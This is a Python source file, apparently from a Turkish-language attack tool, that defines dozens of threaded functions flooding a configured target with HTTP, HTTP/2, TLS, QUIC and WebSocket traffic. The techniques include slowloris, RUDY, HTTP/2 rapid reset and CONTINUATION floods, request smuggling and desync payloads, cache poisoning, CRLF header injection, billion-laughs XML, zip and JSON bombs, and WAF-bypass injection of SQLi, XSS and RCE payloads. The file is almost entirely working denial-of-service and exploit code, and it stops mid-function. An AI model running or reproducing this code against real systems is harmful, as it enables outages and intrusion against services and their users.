def saldiri_http_get(thread_id):
    paths = ['/', '/index.html', '/api', '/login', '/admin', '/wp-admin', '/.env', '/config.php']
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                stats.ekle(False, 0, "HTTP-GET", hata="conn")
                continue
            path = random.choice(paths)
            headers = http_headers(Config.HEDEF_IP)
            req = http_istek_olustur("GET", path, headers)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-GET", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-GET", hata="conn")


def saldiri_http_post(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                stats.ekle(False, 0, "HTTP-POST", hata="conn")
                continue
            body = rb(Config.PAKET_BOYUT)
            headers = http_headers(Config.HEDEF_IP, body_len=len(body))
            headers["Content-Type"] = random.choice([
                "application/x-www-form-urlencoded",
                "application/json",
                "multipart/form-data",
                "text/plain",
            ])
            req = http_istek_olustur("POST", "/", headers, body)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-POST", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-POST", hata="conn")


def saldiri_http_head(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            headers = http_headers(Config.HEDEF_IP)
            req = http_istek_olustur("HEAD", "/", headers)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-HEAD", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-HEAD", hata="conn")


def saldiri_http_options(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            headers = http_headers(Config.HEDEF_IP)
            req = http_istek_olustur("OPTIONS", "*", headers)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-OPTIONS", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-OPTIONS", hata="conn")


def saldiri_http_put(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            path = f"/{rs(8)}.txt"
            body = rb(random.randint(1024, 8192))
            headers = http_headers(Config.HEDEF_IP, body_len=len(body))
            headers["Content-Type"] = "text/plain"
            req = http_istek_olustur("PUT", path, headers, body)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-PUT", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-PUT", hata="conn")


def saldiri_http_delete(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            path = random.choice(["/", "/index.html", "/api", "/admin"])
            headers = http_headers(Config.HEDEF_IP)
            req = http_istek_olustur("DELETE", path, headers)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-DELETE", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-DELETE", hata="conn")


def saldiri_http_trace(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            headers = http_headers(Config.HEDEF_IP)
            headers["Max-Forwards"] = "0"
            req = http_istek_olustur("TRACE", "/", headers)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-TRACE", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-TRACE", hata="conn")


def saldiri_http_patch(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            body = rb(random.randint(512, 4096))
            headers = http_headers(Config.HEDEF_IP, body_len=len(body))
            headers["Content-Type"] = "application/json"
            req = http_istek_olustur("PATCH", "/", headers, body)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-PATCH", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-PATCH", hata="conn")


def saldiri_http_connect(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            hedef = f"{ri()}:{random.randint(1, 65535)}"
            req = f"CONNECT {hedef} HTTP/1.1\r\nHost: {hedef}\r\n\r\n".encode()
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-CONNECT", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-CONNECT", hata="conn")


def saldiri_slowloris(thread_id):
    socks = []
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport(), timeout=2)
            if not s:
                continue
            ua = WAFBypass.rastgele_ua() if Config.WAF_BYPASS else Config.USER_AGENT
            s.send(f"GET /?{random.randint(1,99999)} HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nUser-Agent: {ua}\r\n".encode())
            socks.append(s)
            stats.ekle(True, 100, "SLOWLORIS", "sayfa")
            if len(socks) > 300:
                for old in socks[:150]:
                    try: old.close()
                    except: pass
                socks = socks[150:]
            time.sleep(0.03)
        except:
            stats.ekle(False, 0, "SLOWLORIS", hata="conn")


def saldiri_slowread(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport(), timeout=5)
            if not s:
                continue
            s.send(f"GET / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nUser-Agent: {WAFBypass.rastgele_ua()}\r\n\r\n".encode())
            toplam = 0
            while toplam < 1000 and not Config.DURDUR:
                try:
                    chunk = s.recv(1)
                    if not chunk:
                        break
                    toplam += 1
                    time.sleep(0.1)
                except socket.timeout:
                    break
            s.close()
            stats.ekle(True, toplam, "SLOW-READ", "sayfa")
        except:
            stats.ekle(False, 0, "SLOW-READ", hata="timeout")


def saldiri_rudy(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport(), timeout=2)
            if not s:
                continue
            boundary = "----" + rs(20)
            toplam = random.randint(100000, 10000000)
            req = f"POST / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nContent-Type: multipart/form-data; boundary={boundary}\r\nContent-Length: {toplam}\r\n\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"x.txt\"\r\nContent-Type: text/plain\r\n\r\n"
            s.send(req.encode())
            for _ in range(random.randint(10, 30)):
                if Config.DURDUR:
                    break
                chunk = rb(random.randint(10, 100))
                s.send(chunk)
                time.sleep(random.uniform(0.5, 1.5))
            s.close()
            stats.ekle(True, len(req), "RUDY", "sayfa")
        except:
            stats.ekle(False, 0, "RUDY", hata="conn")


def saldiri_connexhaust(thread_id):
    socks = []
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport(), timeout=2)
            if s:
                socks.append(s)
                stats.ekle(True, 64, "CONN-EXHAUST", "port")
            if len(socks) > 500:
                for old in socks[:250]:
                    try: old.close()
                    except: pass
                socks = socks[250:]
            time.sleep(0.02)
        except:
            stats.ekle(False, 0, "CONN-EXHAUST", hata="conn")


def saldiri_range(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            ranges = ",".join([f"{i}-{i+999}" for i in range(0, 10000, 1000)])
            req = f"GET / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nRange: bytes={ranges}\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "RANGE-ATTACK", "sayfa")
        except:
            stats.ekle(False, 0, "RANGE-ATTACK", hata="conn")


def saldiri_byterange(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            ranges = ",".join([f"{random.randint(0,1000000)}-{random.randint(0,1000000)}" for _ in range(300)])
            req = f"GET / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nRange: bytes={ranges}\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "BYTE-RANGE", "sayfa")
        except:
            stats.ekle(False, 0, "BYTE-RANGE", hata="conn")


def saldiri_query(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            params = "&".join([f"p{i}={rb(4).hex()}" for i in range(200)])
            req = f"GET /?{params} HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "QUERY-BOMB", "sayfa")
        except:
            stats.ekle(False, 0, "QUERY-BOMB", hata="conn")


def saldiri_cookie(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            cookies = "; ".join([f"c{i}={rb(16).hex()}" for i in range(100)])
            req = f"GET / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nCookie: {cookies}\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "COOKIE-BOMB", "sayfa")
        except:
            stats.ekle(False, 0, "COOKIE-BOMB", hata="conn")


def saldiri_oversized(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            bh = 'A' * random.randint(8000, 65535)
            req = f"GET / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nX-Data: {bh}\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "OVERSIZED", "sayfa")
        except:
            stats.ekle(False, 0, "OVERSIZED", hata="conn")


def saldiri_chunked(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            s.sendall(f"POST / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nTransfer-Encoding: chunked\r\n\r\n".encode())
            for _ in range(random.randint(10, 50)):
                cs = random.randint(100, 5000)
                s.sendall(f"{cs:x}\r\n".encode() + rb(cs) + b"\r\n")
            s.sendall(b"0\r\n\r\n")
            s.close()
            stats.ekle(True, 1000, "CHUNKED", "sayfa")
        except:
            stats.ekle(False, 0, "CHUNKED", hata="conn")


def saldiri_pipelining(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            pipelined = ""
            for i in range(50):
                path = random.choice(["/", "/api", "/login", "/admin", "/.env"])
                pipelined += f"GET {path}?{rs(8)} HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nConnection: keep-alive\r\n\r\n"
            s.sendall(pipelined.encode())
            try:
                s.recv(4096)
            except:
                pass
            s.close()
            stats.ekle(True, len(pipelined), "HTTP-PIPELINING", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-PIPELINING", hata="conn")


def saldiri_misdirected(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            sahte_host = f"www.{rs(8)}.com"
            req = f"GET / HTTP/1.1\r\nHost: {sahte_host}\r\nUser-Agent: {WAFBypass.rastgele_ua()}\r\nX-Forwarded-Host: {sahte_host}\r\nX-Forwarded-For: {ri()}\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "HTTP-MISDIRECTED", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-MISDIRECTED", hata="conn")


def saldiri_waf_bypass(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            tip = random.choice(["sqli", "xss", "lfi", "rce", "ssrf", "xxe"])
            payload = WAFBypass.rastgele_payload(tip)
            path = random.choice([
                f"/?q={payload}",
                f"/search?q={payload}",
                f"/api/{payload}",
                f"/{payload}",
                f"/?id={payload}",
            ])
            headers = WAFBypass.bypass_headers()
            headers["Host"] = Config.HEDEF_IP
            hdr_str = "".join(f"{k}: {v}\r\n" for k, v in headers.items())
            req = f"GET {path} HTTP/1.1\r\n{hdr_str}Connection: close\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "WAF-BYPASS", "sayfa")
        except:
            stats.ekle(False, 0, "WAF-BYPASS", hata="conn")


def saldiri_http2(thread_id):
    if not H2_OK:
        return
    while not Config.DURDUR:
        try:
            port = Config.HEDEF_PORT or 443
            sonuc = h2_baglanti(Config.HEDEF_IP, port, use_ssl=True)
            if not sonuc:
                stats.ekle(False, 0, "HTTP2-FLOOD", hata="conn")
                continue
            sock, conn = sonuc
            headers = WAFBypass.bypass_headers() if Config.WAF_BYPASS else {}
            headers["Host"] = Config.HEDEF_IP
            for _ in range(100):
                if Config.DURDUR:
                    break
                path = random.choice(["/", "/api", "/login", "/admin"])
                if h2_istek(sock, conn, "GET", path, headers):
                    stats.ekle(True, 100, "HTTP2-FLOOD", "sayfa")
                else:
                    stats.ekle(False, 0, "HTTP2-FLOOD", hata="conn")
            sock.close()
        except:
            stats.ekle(False, 0, "HTTP2-FLOOD", hata="conn")


def saldiri_h2_rapid_reset(thread_id):
    if not H2_OK:
        return
    while not Config.DURDUR:
        try:
            port = Config.HEDEF_PORT or 443
            sonuc = h2_baglanti(Config.HEDEF_IP, port, use_ssl=True)
            if not sonuc:
                continue
            sock, conn = sonuc
            headers = WAFBypass.bypass_headers() if Config.WAF_BYPASS else {}
            headers["Host"] = Config.HEDEF_IP
            for _ in range(200):
                if Config.DURDUR:
                    break
                stream_id = conn.get_next_available_stream_id()
                try:
                    conn.send_headers(stream_id, [
                        (":method", "GET"),
                        (":path", "/" + rs(8)),
                        (":scheme", "https"),
                        (":authority", Config.HEDEF_IP),
                    ] + [(k.lower(), v) for k, v in headers.items() if k.lower() != "host"])
                    conn.reset_stream(stream_id)
                    sock.sendall(conn.data_to_send())
                    stats.ekle(True, 100, "H2-RAPID-RESET", "sayfa")
                except:
                    stats.ekle(False, 0, "H2-RAPID-RESET", hata="conn")
                    break
            sock.close()
        except:
            stats.ekle(False, 0, "H2-RAPID-RESET", hata="conn")


def saldiri_h2_continuation(thread_id):
    if not H2_OK:
        return
    while not Config.DURDUR:
        try:
            port = Config.HEDEF_PORT or 443
            sonuc = h2_baglanti(Config.HEDEF_IP, port, use_ssl=True)
            if not sonuc:
                continue
            sock, conn = sonuc
            for _ in range(100):
                if Config.DURDUR:
                    break
                stream_id = conn.get_next_available_stream_id()
                try:
                    conn.send_headers(stream_id, [
                        (":method", "GET"),
                        (":path", "/" + rs(4)),
                        (":scheme", "https"),
                        (":authority", Config.HEDEF_IP),
                        ("x-big-header", "A" * 4096),
                    ])
                    conn.send_headers(stream_id, [("x-cont", "B" * 4096)], end_stream=False)
                    sock.sendall(conn.data_to_send())
                    stats.ekle(True, 4096, "H2-CONTINUATION", "sayfa")
                except:
                    stats.ekle(False, 0, "H2-CONTINUATION", hata="conn")
                    break
            sock.close()
        except:
            stats.ekle(False, 0, "H2-CONTINUATION", hata="conn")


def saldiri_h2_settings(thread_id):
    if not H2_OK:
        return
    while not Config.DURDUR:
        try:
            port = Config.HEDEF_PORT or 443
            sonuc = h2_baglanti(Config.HEDEF_IP, port, use_ssl=True)
            if not sonuc:
                continue
            sock, conn = sonuc
            for _ in range(200):
                if Config.DURDUR:
                    break
                try:
                    conn.update_settings({
                        1: random.randint(0, 65535),
                        2: random.randint(0, 1),
                        3: random.randint(0, 100),
                        4: random.randint(0, 65535),
                        5: random.randint(0, 65535),
                    })
                    sock.sendall(conn.data_to_send())
                    stats.ekle(True, 20, "H2-SETTINGS", "sayfa")
                except:
                    stats.ekle(False, 0, "H2-SETTINGS", hata="conn")
                    break
            sock.close()
        except:
            stats.ekle(False, 0, "H2-SETTINGS", hata="conn")


def saldiri_tls(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect((Config.HEDEF_IP, Config.HEDEF_PORT or 443))
            ctx = TLSRandomizer.context_olustur()
            try:
                tls = ctx.wrap_socket(s, server_hostname=Config.HEDEF_IP)
                tls.close()
                stats.ekle(True, 500, "TLS-HANDSHAKE")
            except:
                stats.ekle(False, 0, "TLS-HANDSHAKE", hata="ssl")
        except:
            stats.ekle(False, 0, "TLS-HANDSHAKE", hata="conn")


def saldiri_tls_renegotiation(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect((Config.HEDEF_IP, Config.HEDEF_PORT or 443))
            ctx = TLSRandomizer.context_olustur()
            try:
                tls = ctx.wrap_socket(s, server_hostname=Config.HEDEF_IP)
                for _ in range(3):
                    try:
                        tls.send(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
                    except:
                        pass
                tls.close()
                stats.ekle(True, 1000, "TLS-RENEGOTIATION", "sayfa")
            except:
                stats.ekle(False, 0, "TLS-RENEGOTIATION", hata="ssl")
        except:
            stats.ekle(False, 0, "TLS-RENEGOTIATION", hata="conn")


def saldiri_tls_beast(thread_id):
    ciphers_test = ["RC4-SHA", "DES-CBC3-SHA", "AES128-SHA", "AES256-SHA"]
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect((Config.HEDEF_IP, Config.HEDEF_PORT or 443))
            try:
                ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                ctx.set_ciphers(random.choice(ciphers_test))
                tls = ctx.wrap_socket(s, server_hostname=Config.HEDEF_IP)
                tls.send(rb(1024))
                tls.close()
                stats.ekle(True, 1024, "TLS-BEAST")
            except:
                stats.ekle(False, 0, "TLS-BEAST", hata="ssl")
        except:
            stats.ekle(False, 0, "TLS-BEAST", hata="conn")


def saldiri_smuggling(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            payload = random.choice(WAFBypass.SMUGGLING_PAYLOADS)
            req = payload.replace("target", Config.HEDEF_IP).encode()
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-SMUGGLING", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-SMUGGLING", hata="conn")


def saldiri_desync(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            payloads = [
                f"POST / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG",
                f"POST / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nContent-Length: 6\r\nTransfer-Encoding: identity\r\n\r\n0\r\n\r\nG",
                f"POST / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\nTransfer-Encoding: chunked\r\nTransfer-encoding: cow\r\n\r\n0\r\n\r\nG",
            ]
            req = random.choice(payloads).encode()
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "HTTP-DESYNC", "sayfa")
        except:
            stats.ekle(False, 0, "HTTP-DESYNC", hata="conn")


def saldiri_cache_poison(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            cache_buster = rs(10)
            sahte_host = f"evil-{rs(6)}.com"
            req = (
                f"GET /?cb={cache_buster} HTTP/1.1\r\n"
                f"Host: {Config.HEDEF_IP}\r\n"
                f"X-Forwarded-Host: {sahte_host}\r\n"
                f"X-Forwarded-Scheme: {random.choice(['http','https'])}\r\n"
                f"X-Forwarded-Proto: https\r\n"
                f"X-Original-URL: /admin\r\n"
                f"Cache-Control: no-cache\r\n\r\n"
            )
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "CACHE-POISON", "sayfa")
        except:
            stats.ekle(False, 0, "CACHE-POISON", hata="conn")


def saldiri_header_injection(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            payload = random.choice([
                f"/?a=%0d%0aSet-Cookie:evil=1",
                f"/?a=%0aX-Injected:1",
                f"/?a=%0d%0a%0d%0a<html>evil</html>",
                f"/?a=%E5%98%8A%E5%98%8DSet-Cookie:evil=1",
            ])
            req = f"GET {payload} HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "HEADER-INJECTION", "sayfa")
        except:
            stats.ekle(False, 0, "HEADER-INJECTION", hata="conn")


def saldiri_verb_tamper(thread_id):
    verbs = ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS",
             "TRACE", "CONNECT", "PROPFIND", "PROPPATCH", "MKCOL",
             "COPY", "MOVE", "LOCK", "UNLOCK", "SEARCH", "PURGE",
             "get", "Get", "GET ", "G ET", "G\x00ET"]
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            verb = random.choice(verbs)
            req = f"{verb} / HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "VERB-TAMPER", "sayfa")
        except:
            stats.ekle(False, 0, "VERB-TAMPER", hata="conn")


def saldiri_host_fuzz(thread_id):
    hostlar = [
        "localhost", "127.0.0.1", "0.0.0.0", "::1", "169.254.169.254",
        "metadata.google.internal", "internal", "admin", "administrator",
        "127.0.0.1:80", "127.0.0.1:443", "127.0.0.1:22",
    ]
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            host = random.choice(hostlar + [f"{rs(8)}.com", Config.HEDEF_IP])
            req = f"GET / HTTP/1.1\r\nHost: {host}\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "HOST-FUZZ", "sayfa")
        except:
            stats.ekle(False, 0, "HOST-FUZZ", hata="conn")


def saldiri_url_fuzz(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            path = random.choice([
                "/" + rs(20), "/" + rs(20) + ".php",
                "/" + rs(20) + "/../..", "/./" + rs(20),
                "/%2e%2e/" + rs(20), "/" + rs(20) + "?" + rs(10),
            ])
            req = f"GET {path} HTTP/1.1\r\nHost: {Config.HEDEF_IP}\r\n\r\n"
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "URL-FUZZ", "sayfa")
        except:
            stats.ekle(False, 0, "URL-FUZZ", hata="conn")


def saldiri_https_lowcps(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, Config.HEDEF_PORT or 443, timeout=3)
            if not s:
                continue
            for _ in range(random.randint(5, 20)):
                if Config.DURDUR:
                    break
                try:
                    s.sendall(b"X-Pad: " + rb(random.randint(10, 100)) + b"\r\n")
                    time.sleep(random.uniform(0.5, 1.5))
                except:
                    break
            try:
                s.close()
            except:
                pass
            stats.ekle(True, 100, "HTTPS-LOWCPS", "sayfa")
        except:
            stats.ekle(False, 0, "HTTPS-LOWCPS", hata="conn")


def saldiri_json_bomb(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            depth = random.randint(500, 5000)
            body = b'{"a":' * depth + b'1' + b'}' * depth
            headers = http_headers(Config.HEDEF_IP, body_len=len(body))
            headers["Content-Type"] = "application/json"
            req = http_istek_olustur("POST", "/api", headers, body)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "JSON-BOMB", "sayfa")
        except:
            stats.ekle(False, 0, "JSON-BOMB", hata="conn")


def saldiri_xml_bomb(thread_id):
    laughs = '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">'
    for i in range(1, 10):
        laughs += f'<!ENTITY lol{i} "' + ('&lol' + (str(i-1) if i > 1 else '') + ';') * 10 + '">'
    laughs += ']><lolz>&lol9;</lolz>'
    body = laughs.encode()
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            headers = http_headers(Config.HEDEF_IP, body_len=len(body))
            headers["Content-Type"] = "application/xml"
            req = http_istek_olustur("POST", "/", headers, body)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "XML-BOMB", "sayfa")
        except:
            stats.ekle(False, 0, "XML-BOMB", hata="conn")


def saldiri_zip_bomb(thread_id):
    import io
    import zipfile
    bomb = io.BytesIO()
    with zipfile.ZipFile(bomb, 'w', zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("big.txt", b"\x00" * (1024 * 1024 * 10))
    bomb_data = bomb.getvalue()
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            boundary = "----" + rs(20)
            body = (
                f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"bomb.zip\"\r\n"
                f"Content-Type: application/zip\r\n\r\n"
            ).encode() + bomb_data + f"\r\n--{boundary}--\r\n".encode()
            headers = http_headers(Config.HEDEF_IP, body_len=len(body))
            headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
            req = http_istek_olustur("POST", "/upload", headers, body)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "ZIP-BOMB", "sayfa")
        except:
            stats.ekle(False, 0, "ZIP-BOMB", hata="conn")


def saldiri_graphql_intro(thread_id):
    query = {"query": "{__schema{types{name fields{name type{name}}}}}"}
    body = json.dumps(query).encode()
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            headers = http_headers(Config.HEDEF_IP, body_len=len(body))
            headers["Content-Type"] = "application/json"
            req = http_istek_olustur("POST", "/graphql", headers, body)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "GRAPHQL-INTRO", "sayfa")
        except:
            stats.ekle(False, 0, "GRAPHQL-INTRO", hata="conn")


def saldiri_graphql_deep(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            depth = random.randint(20, 100)
            q = "{user" + "{friends" * depth + "{name}" + "}" * depth + "}"
            body = json.dumps({"query": q}).encode()
            headers = http_headers(Config.HEDEF_IP, body_len=len(body))
            headers["Content-Type"] = "application/json"
            req = http_istek_olustur("POST", "/graphql", headers, body)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "GRAPHQL-DEEP", "sayfa")
        except:
            stats.ekle(False, 0, "GRAPHQL-DEEP", hata="conn")


def saldiri_websocket(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            key = base64.b64encode(rb(16)).decode()
            req = (
                f"GET /ws HTTP/1.1\r\n"
                f"Host: {Config.HEDEF_IP}\r\n"
                f"Upgrade: websocket\r\n"
                f"Connection: Upgrade\r\n"
                f"Sec-WebSocket-Key: {key}\r\n"
                f"Sec-WebSocket-Version: 13\r\n\r\n"
            )
            s.sendall(req.encode())
            for _ in range(random.randint(10, 50)):
                if Config.DURDUR:
                    break
                mask = rb(4)
                payload = rb(random.randint(1, 1024))
                frame = bytes([0x81, 0x80 | len(payload)]) + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
                s.sendall(frame)
            s.close()
            stats.ekle(True, 1024, "WEBSOCKET", "sayfa")
        except:
            stats.ekle(False, 0, "WEBSOCKET", hata="conn")


def saldiri_http3(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                pkt = bytes.fromhex("c000000001088394c8f03e5157080000449e00000002")
                pkt += rb(random.randint(500, 1200))
                sock.sendto(pkt, (Config.HEDEF_IP, Config.HEDEF_PORT or 443))
                stats.ekle(True, len(pkt), "HTTP3-QUIC")
            except:
                stats.ekle(False, 0, "HTTP3-QUIC", hata="conn")
        sock.close()
    except:
        pass


def saldiri_h2_hpack_bomb(thread_id):
    if not H2_OK:
        return
    while not Config.DURDUR:
        try:
            port = Config.HEDEF_PORT or 443
            sonuc = h2_baglanti(Config.HEDEF_IP, port, use_ssl=True)
            if not sonuc:
                continue
            sock, conn = sonuc
            for _ in range(50):
                if Config.DURDUR:
                    break
                stream_id = conn.get_next_available_stream_id()
                try:
                    custom_headers = [(f"x-{rs(6)}", rb(32).hex()) for _ in range(200)]
                    conn.send_headers(stream_id, [
                        (":method", "GET"),
                        (":path", "/"),
                        (":scheme", "https"),
                        (":authority", Config.HEDEF_IP),
                    ] + custom_headers)
                    sock.sendall(conn.data_to_send())
                    stats.ekle(True, 6400, "H2-HPACK-BOMB", "sayfa")
                except:
                    break
            sock.close()
        except:
            stats.ekle(False, 0, "H2-HPACK-BOMB", hata="conn")


def saldiri_cors_misconfig(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            origin = f"https://evil-{rs(8)}.com"
            req = (
                f"GET / HTTP/1.1\r\n"
                f"Host: {Config.HEDEF_IP}\r\n"
                f"Origin: {origin}\r\n"
                f"Access-Control-Request-Method: GET\r\n"
                f"Access-Control-Request-Headers: x-evil\r\n\r\n"
            )
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "CORS-MISCONFIG", "sayfa")
        except:
            stats.ekle(False, 0, "CORS-MISCONFIG", hata="conn")


def saldiri_xff_chain(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            chain = ", ".join(ri() for _ in range(100))
            req = (
                f"GET / HTTP/1.1\r\n"
                f"Host: {Config.HEDEF_IP}\r\n"
                f"X-Forwarded-For: {chain}\r\n"
                f"X-Real-IP: {chain}\r\n\r\n"
            )
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "XFF-CHAIN", "sayfa")
        except:
            stats.ekle(False, 0, "XFF-CHAIN", hata="conn")


def saldiri_cache_buster(thread_id):
    while not Config.DURDUR:
